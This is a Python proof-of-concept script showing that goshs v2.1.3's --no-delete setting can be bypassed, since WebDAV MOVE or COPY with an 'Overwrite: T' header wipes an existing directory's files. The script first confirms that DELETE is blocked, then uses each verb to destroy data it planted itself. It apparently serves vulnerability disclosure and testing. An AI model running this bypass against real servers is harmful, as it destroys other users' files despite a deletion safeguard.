#!/usr/bin/env python3
"""goshs v2.1.3 --webdav --no-delete bypass: WebDAV MOVE/COPY with
"Overwrite: T" makes x/net/webdav call FileSystem.RemoveAll(dst), which
goshs never checks against NoDelete (only the DELETE verb is guarded)."""
import sys, uuid, http.client, urllib.parse

def main():
    if len(sys.argv) != 2:
        print("usage: proof.py http://127.0.0.1:8000"); return 1
    u = urllib.parse.urlparse(sys.argv[1])
    host = u.hostname or "127.0.0.1"
    web_port = u.port or 8000
    dav_port = web_port + 1  # goshs default: WebDAV port = HTTP port + 1 (8001)
    dav = "http://%s:%d" % (host, dav_port)

    def req(method, path, body=None, headers=None, port=dav_port):
        c = http.client.HTTPConnection(host, port, timeout=15)
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse(); data = r.read(); c.close()
        return r.status, data

    tag = uuid.uuid4().hex[:8]
    ok_all = True
    for verb in ("MOVE", "COPY"):
        d = "/victim_%s_%s" % (verb.lower(), tag)
        src = "/junk_%s_%s.txt" % (verb.lower(), tag)
        # --- set up data an earlier user uploaded (uploads are allowed) ---
        s, _ = req("MKCOL", d + "/"); assert s == 201, ("MKCOL", s)
        for n in ("a.txt", "b.txt"):
            s, _ = req("PUT", "%s/%s" % (d, n), body=b"precious " + n.encode()); assert s in (201, 204), ("PUT", s)
        s, b = req("GET", d + "/a.txt"); assert s == 200 and b == b"precious a.txt"
        # --- control: the no-delete rule holds for DELETE ---
        s1, _ = req("DELETE", d + "/a.txt")
        s2, _ = req("DELETE", d + "/")
        s3, b3 = req("GET", d + "/a.txt")
        print("[%s] control: DELETE file -> %d, DELETE dir -> %d, file still there: %s" % (verb, s1, s2, s3 == 200))
        if not (s1 == 403 and s2 == 403 and s3 == 200 and b3 == b"precious a.txt"):
            print("control failed: no-delete not in effect"); return 1
        # also via the main HTTP port
        s4, _ = req("DELETE", d + "/a.txt", port=web_port)
        s5, _ = req("GET", d + "/a.txt")
        print("[%s] control: DELETE on HTTP port %d -> %d, file still there: %s" % (verb, web_port, s4, s5 == 200))
        if s5 != 200:
            print("control failed"); return 1
        # --- gap: MOVE/COPY onto the directory with Overwrite: T ---
        s, _ = req("PUT", src, body=b"junk"); assert s in (201, 204)
        s, _ = req(verb, src, headers={"Destination": dav + d, "Overwrite": "T"})
        ga, _ = req("GET", d + "/a.txt")
        gb, _ = req("GET", d + "/b.txt")
        gd, body = req("GET", d)
        print("[%s] %s %s -> %s (Overwrite: T) -> %d; a.txt -> %d, b.txt -> %d, %s now holds %r" %
              (verb, verb, src, d, s, ga, gb, d, body[:20]))
        gap = s in (201, 204) and ga == 404 and gb == 404 and gd == 200 and body == b"junk"
        print("[%s] existing files destroyed despite --no-delete: %s" % (verb, gap))
        ok_all = ok_all and gap
    if ok_all:
        print("PROOF: OK"); return 0
    print("PROOF: FAILED"); return 1

if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as e:
        print("error:", e); sys.exit(1)
